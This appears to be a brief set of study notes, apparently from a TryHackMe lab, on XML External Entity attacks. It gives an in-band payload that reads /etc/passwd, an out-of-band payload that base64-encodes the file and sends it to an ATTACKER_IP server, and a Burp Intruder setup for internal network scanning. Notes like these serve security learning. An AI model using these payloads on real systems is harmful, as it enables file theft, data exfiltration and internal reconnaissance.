## In-Band XXE
```
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>

```
### What it does:
Defines an external entity that reads the local file /etc/passwd.
When &xxe; is referenced in the XML body, the file contents are returned directly in the server’s response (in-band).

## Out-of-Band (OOB) XXE
```
<!ENTITY % cmd SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oobxxe "<!ENTITY exfil SYSTEM 'http://ATTACKER_IP:1337/?data=%cmd;'>">
%oobxxe;

```
### What it does:
Reads /etc/passwd, base64‑encodes it, and forces the XML parser to make an outgoing HTTP request to the attacker server containing the file contents.
Used when no response is reflected (blind XXE).

## Internal Network Scanning (Burp Intruder + In-Band XXE)
```
<?xml version="1.0" encoding="UTF-8"?>
<contact>
  <name>test</name>
  <email>hello@test.thm</email>
  <message>wsedftrhyu</message>
</contact>

```
What it does:
This base XML request is sent through Burp Intruder while injecting in‑band XXE payloads that reference internal IPs or services.
Differences in responses (timeouts, errors, data returned) are used to identify live internal hosts and open services.
